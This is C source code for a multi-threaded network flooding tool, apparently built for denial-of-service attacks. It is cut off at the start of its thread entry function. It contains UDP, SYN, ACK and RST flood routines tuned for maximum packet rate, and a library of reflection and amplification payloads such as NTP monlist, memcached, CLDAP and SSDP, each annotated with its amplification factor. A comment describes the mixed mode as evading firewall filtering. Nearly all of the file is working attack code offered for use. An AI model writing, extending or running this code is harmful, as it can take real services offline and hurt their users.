#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/epoll.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           8192
#define MAX_PAYLOADS        10000
#define SOCKETS_PER_THREAD  16
#define TIME_CHECK_INTERVAL 2048
#define SNDBUF_SIZE         (128 * 1024 * 1024)  /* 128MB send buffer */
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507                /* max UDP payload */
#define UDP_SEGMENT          103                 /* if not defined */
#define GSO_INNER_BURST     32
#define SENDMMSG_INNER_BURST 16
#define NUM_GSO_BUFFERS     2

/* TCP attack constants */
#define TCP_CONNECT_BATCH   256                  /* connections per batch */
#define TCP_MAX_CONCURRENT  1024                 /* max concurrent connections */
#define TCP_JUNK_SIZE       1460                 /* MSS-sized junk data */

/* Attack method IDs */
#define METHOD_UDP          0
#define METHOD_SYN          1
#define METHOD_ACK          2
#define METHOD_RST          3
#define METHOD_MIXED        4    /* All methods combined */

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;
    int method;          /* attack method */
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
} thread_arg_t;

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE] __attribute__((aligned(64)));
static int payload_lens[MAX_PAYLOADS] __attribute__((aligned(64)));
static int total_payloads = 0;

static __thread int shuffle_table[MAX_PAYLOADS];
static __thread int shuffle_pos = 0;

/* ==================== FAST PRNG (xorshift128+) ==================== */
static __thread uint64_t s0, s1;

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (s0 == 0) s0 = 0xdeadbeefcafe1234ULL;
    if (s1 == 0) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0;
    uint64_t y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

static void build_shuffle_table(void) {
    for (int i = 0; i < total_payloads; i++)
        shuffle_table[i] = i;
    for (int i = total_payloads - 1; i > 0; i--) {
        int j = fast_rand() % (i + 1);
        int tmp = shuffle_table[i];
        shuffle_table[i] = shuffle_table[j];
        shuffle_table[j] = tmp;
    }
    shuffle_pos = 0;
}

static inline int next_payload_idx(void) {
    if (__builtin_expect(shuffle_pos >= total_payloads, 0)) {
        build_shuffle_table();
    }
    return shuffle_table[shuffle_pos++];
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {
    /* --- Minecraft Server List Ping --- */
    const unsigned char mc_ping[] = "\xFE\x01";
    add_payload(mc_ping, sizeof(mc_ping) - 1);

    /* --- Valve Source Engine Query --- */
    const unsigned char valve_ping[] = "\xFF\xFF\xFF\xFFTSource Engine Query";
    add_payload(valve_ping, sizeof(valve_ping) - 1);

    /* --- NTP Monlist (amplification ~557x) --- */
    const unsigned char ntp_amp[] = "\x17\x00\x03\x2a\x00\x00\x00\x00";
    add_payload(ntp_amp, sizeof(ntp_amp));

    /* --- DNS Standard Query --- */
    const unsigned char dns_flood[] = "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_flood, sizeof(dns_flood) - 1);

    /* --- CLDAP (amplification ~56x) --- */
    const unsigned char cldap[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap, sizeof(cldap) - 1);

    /* --- SSDP (amplification ~30x) --- */
    const unsigned char ssdp[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:ssdp:all\r\nMX:2\r\n\r\n";
    add_payload(ssdp, sizeof(ssdp) - 1);

    /* --- HTTP Probe --- */
    const unsigned char http_probe[] = "GET /cdn-cgi/trace HTTP/1.1\r\nHost: example.com\r\n\r\n";
    add_payload(http_probe, sizeof(http_probe) - 1);

    /* --- DNS ANY Query (amplification ~28x) --- */
    const unsigned char dns_any[] = "\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06govdot\x03com\x00\x00\xFF\x00\x01";
    add_payload(dns_any, sizeof(dns_any) - 1);

    /* --- mDNS (amplification ~5x) --- */
    const unsigned char mDNS[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mDNS, sizeof(mDNS) - 1);

    /* --- Quake3 getstatus --- */
    const unsigned char q3status[] = "\xFF\xFF\xFF\xFFgetstatus";
    add_payload(q3status, sizeof(q3status) - 1);

    /* --- Memcached (amplification ~51000x) --- */
    const unsigned char memcached_payload[] = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n";
    add_payload(memcached_payload, sizeof(memcached_payload) - 1);

    /* --- CharGEN --- */
    const unsigned char chargen[] = "\x00";
    add_payload(chargen, sizeof(chargen));

    /* --- SNMP v2c public (amplification ~6x) --- */
    const unsigned char snmp[] = "\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x71\xb6\xe1\x0d\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00";
    add_payload(snmp, sizeof(snmp) - 1);

    /* --- WS-Discovery (amplification ~150x) --- */
    const unsigned char wsd[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\" "
        "xmlns:wsa=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
        "xmlns:wsd=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
        "<soap:Header>"
        "<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>"
        "<wsa:MessageID>urn:uuid:12345678-abcd-efff-1234-abcdefabcdef</wsa:MessageID>"
        "<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>"
        "</soap:Header>"
        "<soap:Body><wsd:Probe/></soap:Body>"
        "</soap:Envelope>";
    add_payload((unsigned char *)wsd, strlen((char *)wsd));

    /* --- CoAP Discovery (amplification ~30x) --- */
    const unsigned char coap[] = "\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap, sizeof(coap) - 1);

    /* --- STUN Binding Request --- */
    const unsigned char stun[] = "\x00\x01\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(stun, sizeof(stun));

    /* --- OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2 --- */
    const unsigned char openvpn[] = "\x38\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(openvpn, sizeof(openvpn) - 1);

    /* --- ARD Apple Remote Desktop (amplification ~35x) --- */
    const unsigned char ard[] = "\x00\x14\x00\x01\x03";
    add_payload(ard, sizeof(ard) - 1);

    /* --- Portmap/RPC (amplification ~7x) --- */
    const unsigned char portmap[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap, sizeof(portmap) - 1);

    /* --- QUIC Initial (Version Negotiation trigger) --- */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0;
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08;
    add_payload(quic_init, 1200);

    /* --- Citrix (amplification ~36x) --- */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);

    /* --- RDP over UDP (MS-RDPEUDP) --- */
    const unsigned char rdp_udp[] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_udp, sizeof(rdp_udp) - 1);

    /* --- Teamspeak 3 serverinfo --- */
    const unsigned char ts3[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02";
    add_payload(ts3, sizeof(ts3) - 1);

    /* --- DVR/CCTV Discovery --- */
    const unsigned char dvr[] = "\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dvr, sizeof(dvr) - 1);

    /* --- Sentinel License Manager (amplification ~6x) --- */
    const unsigned char sentinel[] = "\x7a\x00\x00\x00\x00\x00";
    add_payload(sentinel, sizeof(sentinel) - 1);

    /* --- TFTP Read Request --- */
    const unsigned char tftp[] = "\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp, sizeof(tftp) - 1);

    /* --- Ubiquiti Discovery --- */
    const unsigned char ubnt[] = "\x01\x00\x00\x00";
    add_payload(ubnt, sizeof(ubnt) - 1);

    /* --- DHCPDiscover --- */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; dhcp[1] = 0x01; dhcp[2] = 0x06; dhcp[3] = 0x00;
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63;
    dhcp[240] = 0x35; dhcp[241] = 0x01; dhcp[242] = 0x01;
    dhcp[243] = 0xff;
    add_payload(dhcp, 244);

    /* --- Wireguard Initiation (Type 1) --- */
    unsigned char wg[148];
    memset(wg, 0, sizeof(wg));
    wg[0] = 0x01;
    wg[1] = 0x00; wg[2] = 0x00; wg[3] = 0x00;
    add_payload(wg, sizeof(wg));

    /* --- SIP OPTIONS flood --- */
    const char sip[] = "OPTIONS sip:test@target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:test@1.1.1.1>;tag=abcd\r\n"
        "To: <sip:test@target>\r\n"
        "Call-ID: abcdef@1.1.1.1\r\n"
        "CSeq: 1 OPTIONS\r\n"
        "Max-Forwards: 70\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip, strlen(sip));

    /* --- IPMI RMCP GetChannelAuth --- */
    const unsigned char ipmi[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5";
    add_payload(ipmi, sizeof(ipmi) - 1);

    /* ===================== v4.0 NEW PROTOCOL PAYLOADS ===================== */

    /* --- LDAP Search Request (amplification ~46x) --- */
    const unsigned char ldap_search[] =
        "\x30\x84\x00\x00\x00\x2d\x02\x01\x07\x63\x84\x00\x00\x00\x24\x04\x00"
        "\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x64\x01\x01\x00\x87\x0b"
        "\x6f\x62\x6a\x65\x63\x74\x43\x6c\x61\x73\x73\x30\x84\x00\x00\x00\x00";
    add_payload(ldap_search, sizeof(ldap_search) - 1);

    /* --- NetBIOS Name Service (amplification ~4x) --- */
    const unsigned char nbns[] =
        "\x80\x94\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        "\x20\x43\x4b\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
        "\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41"
        "\x41\x00\x00\x21\x00\x01";
    add_payload(nbns, sizeof(nbns) - 1);

    /* --- RIPv1 Request (amplification ~131x) --- */
    const unsigned char ripv1[] =
        "\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        "\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x10";
    add_payload(ripv1, sizeof(ripv1) - 1);

    /* --- Kad/eDonkey Bootstrap Request --- */
    const unsigned char kad[] = "\xe4\x00\x00\x00\x00\x00\x00\x00\x01";
    add_payload(kad, sizeof(kad) - 1);

    /* --- Steam Server Info Query --- */
    const unsigned char steam_info[] = "\xFF\xFF\xFF\xFF\x54Source Engine Query\x00";
    add_payload(steam_info, sizeof(steam_info) - 1);

    /* --- DTLS 1.0 ClientHello (amplification ~5x) --- */
    unsigned char dtls_hello[200];
    memset(dtls_hello, 0, sizeof(dtls_hello));
    dtls_hello[0]  = 0x16;
    dtls_hello[1]  = 0xfe; dtls_hello[2]  = 0xff;
    dtls_hello[3]  = 0x00; dtls_hello[4]  = 0x00;
    dtls_hello[5]  = 0x00; dtls_hello[6]  = 0x00; dtls_hello[7]  = 0x00;
    dtls_hello[8]  = 0x00; dtls_hello[9]  = 0x00; dtls_hello[10] = 0x01;
    dtls_hello[11] = 0x00; dtls_hello[12] = (sizeof(dtls_hello) - 13) & 0xFF;
    dtls_hello[13] = 0x01;
    dtls_hello[14] = 0x00; dtls_hello[15] = 0x00;
    dtls_hello[16] = (sizeof(dtls_hello) - 25) & 0xFF;
    dtls_hello[17] = 0x00; dtls_hello[18] = 0x00;
    dtls_hello[19] = 0x00; dtls_hello[20] = 0x00; dtls_hello[21] = 0x00;
    dtls_hello[22] = 0x00; dtls_hello[23] = 0x00;
    dtls_hello[24] = (sizeof(dtls_hello) - 25) & 0xFF;
    dtls_hello[25] = 0xfe; dtls_hello[26] = 0xff;
    dtls_hello[59] = 0x00;
    dtls_hello[60] = 0x00;
    dtls_hello[61] = 0x00; dtls_hello[62] = 0x02;
    dtls_hello[63] = 0x00; dtls_hello[64] = 0xFF;
    dtls_hello[65] = 0x01; dtls_hello[66] = 0x00;
    add_payload(dtls_hello, sizeof(dtls_hello));

    /* --- DNS TXT Query (amplification ~10x) --- */
    const unsigned char dns_txt[] =
        "\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        "\x06google\x03com\x00\x00\x10\x00\x01";
    add_payload(dns_txt, sizeof(dns_txt) - 1);

    /* --- RADIUS Access-Request --- */
    const unsigned char radius[] =
        "\x01\x00\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00"
        "\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(radius, sizeof(radius) - 1);

    /* ===================== Max-size random junk payloads ===================== */
    srand(time(NULL) ^ getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        int len;
        int r = rand() % 100;
        if (r < 50)      len = MAX_PACKET_SIZE;
        else if (r < 80)  len = 1000 + (rand() % 472);
        else               len = 200 + (rand() % 800);
        for (int j = 0; j < len; j++) {
            payloads[total_payloads][j] = rand() % 256;
        }
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== SOCKET SETUP (UDP) ==================== */
static inline void setup_udp_socket(int sock, config_t *cfg) {
    int reuse = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(sock, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));
    int sndbuf = SNDBUF_SIZE;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int flags = fcntl(sock, F_GETFL, 0);
    if (flags >= 0) fcntl(sock, F_SETFL, flags | O_NONBLOCK);

    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);
    connect(sock, (struct sockaddr *)&target, sizeof(target));
}

/* ==================== TCP HELPER: Make socket non-blocking ==================== */
static inline void make_nonblocking(int fd) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags >= 0) fcntl(fd, F_SETFL, flags | O_NONBLOCK);
}

/* ==================== TCP HELPER: Create TCP socket to target ==================== */
static inline int create_tcp_socket(config_t *cfg) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;

    make_nonblocking(sock);

    int reuse = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    int sndbuf = SNDBUF_SIZE;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    /* Disable Nagle for maximum packet rate */
    int nodelay = 1;
    setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &nodelay, sizeof(nodelay));

    return sock;
}

/* ================================================================
 *  METHOD: SYN FLOOD (no raw socket)
 *  Technique: Non-blocking connect() = kernel sends SYN packet
 *  Then immediately close → half-open connection exhaustion
 *  Each connect() = 1 SYN packet sent by kernel
 * ================================================================ */
static void flood_syn(config_t *cfg, int thread_id) {
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int loop_count = 0;
    int batch = TCP_CONNECT_BATCH;
    int sock_pool[TCP_MAX_CONCURRENT];
    int pool_size = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Open batch of connections → each sends SYN */
        for (int i = 0; i < batch; i++) {
            int sock = create_tcp_socket(cfg);
            if (sock < 0) continue;

            connect(sock, (struct sockaddr *)&target, sizeof(target));
            /* connect returns -1 with EINPROGRESS for non-blocking — SYN is already sent */

            if (pool_size < TCP_MAX_CONCURRENT) {
                sock_pool[pool_size++] = sock;
            } else {
                close(sock);
            }
        }

        /* Drain pool — close old connections to free FDs */
        if (pool_size >= TCP_MAX_CONCURRENT) {
            for (int i = 0; i < pool_size; i++) {
                close(sock_pool[i]);
            }
            pool_size = 0;
        }
    }

    /* Cleanup remaining */
    for (int i = 0; i < pool_size; i++) close(sock_pool[i]);
}

/* ================================================================
 *  METHOD: ACK FLOOD (no raw socket)
 *  Technique: Complete TCP handshake → send() junk data rapidly
 *  Each send() generates TCP ACK+PSH packets
 *  Overwhelms target with data processing + ACK storm
 * ================================================================ */
static void flood_ack(config_t *cfg, int thread_id) {
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);

    /* Pre-generate random junk data for sending */
    char junk_data[TCP_JUNK_SIZE];
    for (int i = 0; i < TCP_JUNK_SIZE; i++)
        junk_data[i] = (char)(fast_rand() & 0xFF);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int loop_count = 0;
    int active_socks[TCP_MAX_CONCURRENT];
    int num_active = 0;

    while (1) {
        if (++loop_count >= (TIME_CHECK_INTERVAL / 4)) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Maintain pool of active connections */
        while (num_active < TCP_MAX_CONCURRENT) {
            int sock = create_tcp_socket(cfg);
            if (sock < 0) break;

            int ret = connect(sock, (struct sockaddr *)&target, sizeof(target));
            if (ret < 0 && errno != EINPROGRESS) {
                close(sock);
                continue;
            }
            active_socks[num_active++] = sock;
        }

        /* Blast data on all active connections — generates ACK+PSH packets */
        int new_active = 0;
        for (int i = 0; i < num_active; i++) {
            /* Randomize junk periodically */
            if ((i & 0x1F) == 0) {
                uint64_t r = fast_rand();
                memcpy(junk_data, &r, sizeof(r));
            }

            ssize_t sent = send(active_socks[i], junk_data, TCP_JUNK_SIZE, MSG_DONTWAIT | MSG_NOSIGNAL);
            if (sent < 0 && (errno == EPIPE || errno == ECONNRESET || errno == ENOTCONN)) {
                close(active_socks[i]);
                /* Replace with new connection */
                int sock = create_tcp_socket(cfg);
                if (sock >= 0) {
                    connect(sock, (struct sockaddr *)&target, sizeof(target));
                    active_socks[new_active++] = sock;
                }
            } else {
                active_socks[new_active++] = active_socks[i];
            }
        }
        num_active = new_active;
    }

    for (int i = 0; i < num_active; i++) close(active_socks[i]);
}

/* ================================================================
 *  METHOD: RST FLOOD (no raw socket)
 *  Technique: connect() + SO_LINGER(0) + close()
 *  SO_LINGER with timeout=0 forces kernel to send RST instead
 *  of graceful FIN. Each close() = 1 RST packet
 * ================================================================ */
static void flood_rst(config_t *cfg, int thread_id) {
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &target.sin_addr);

    struct linger ling;
    ling.l_onoff = 1;
    ling.l_linger = 0;   /* Immediate RST on close */

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int loop_count = 0;
    int batch = TCP_CONNECT_BATCH;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        for (int i = 0; i < batch; i++) {
            int sock = create_tcp_socket(cfg);
            if (sock < 0) continue;

            /* Set SO_LINGER: on close, send RST immediately */
            setsockopt(sock, SOL_SOCKET, SO_LINGER, &ling, sizeof(ling));

            /* Non-blocking connect → SYN sent */
            connect(sock, (struct sockaddr *)&target, sizeof(target));

            /* Immediate close → RST sent (due to SO_LINGER l_linger=0) */
            close(sock);
        }
    }
}

/* ==================== GSO FLOOD (UDP) — v4.0 DOUBLE-BUFFER ==================== */
static void flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[s] < 0) { socks[s] = socks[0]; continue; }
        setup_udp_socket(socks[s], cfg);
    }

    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buffers[NUM_GSO_BUFFERS];
    for (int b = 0; b < NUM_GSO_BUFFERS; b++) {
        gso_buffers[b] = (char *)aligned_alloc(64, total_size);
        if (!gso_buffers[b]) {
            gso_buffers[b] = (char *)malloc(total_size);
            if (!gso_buffers[b]) return;
        }
    }

    for (int b = 0; b < NUM_GSO_BUFFERS; b++) {
        int offset = 0;
        while (offset < total_size) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > seg_size) len = seg_size;
            if (offset + len > total_size) len = total_size - offset;
            memcpy(gso_buffers[b] + offset, payloads[idx], len);
            int padded = seg_size;
            if (offset + padded > total_size) padded = total_size - offset;
            if (padded > len) memset(gso_buffers[b] + offset + len, 0, padded - len);
            offset += padded;
        }
    }

    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct msghdr msg;
    struct iovec iov;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;
    int buf_idx = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

            int refresh_buf = buf_idx ^ 1;
            int offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buffers[refresh_buf] + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
            buf_idx = refresh_buf;
        }

        iov.iov_base = gso_buffers[buf_idx];
        iov.iov_len = total_size;

        for (int burst = 0; burst < GSO_INNER_BURST; burst++) {
            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            sendmsg(cur_sock, &msg, MSG_DONTWAIT | MSG_NOSIGNAL);
        }
    }

    for (int b = 0; b < NUM_GSO_BUFFERS; b++) free(gso_buffers[b]);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD (UDP) — v4.0 INNER BURST ==================== */
static void flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = socket(AF_INET, SOCK_DGRAM, 0);
        if (socks[s] < 0) { socks[s] = socks[0]; continue; }
        setup_udp_socket(socks[s], cfg);
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    struct iovec iov[MAX_BURST];
    struct mmsghdr msgs[MAX_BURST];

    memset(msgs, 0, sizeof(struct mmsghdr) * burst);
    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        for (int i = 0; i < burst; i++) {
            int idx = next_payload_idx();
            if (i + 1 < burst) {
                int next_idx = (shuffle_pos < total_payloads) ? shuffle_table[shuffle_pos] : 0;
                __builtin_prefetch(payloads[next_idx], 0, 1);
            }
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len = len;
        }

        for (int inner = 0; inner < SENDMMSG_INNER_BURST; inner++) {
            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            sendmmsg(cur_sock, msgs, burst, MSG_DONTWAIT | MSG_NOSIGNAL);
        }
    }

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ================================================================
 *  METHOD: MIXED (All methods at once)
 *  Distributes threads across all attack methods for maximum
 *  protocol diversity — harder to filter at firewall level
 * ================================================================ */
static void flood_mixed(config_t *cfg, int thread_id) {
    int method_id = thread_id % 4;  /* Cycle: UDP, SYN, ACK, RST */
    switch (method_id) {
        case 0:
            if (cfg->use_gso) flood_gso(cfg, thread_id);
            else flood_sendmmsg(cfg, thread_id);
            break;
        case 1: flood_syn(cfg, thread_id); break;
        case 2: flood_ack(cfg, thread_id); break;
        case 3: flood_rst(cfg, thread_id); break;
    }
}

/* ==================== THREAD ENTRY ==================== */
void* flood_thread(void *arg) {
    thread_arg_t *thread = (thread_arg_t *)arg;
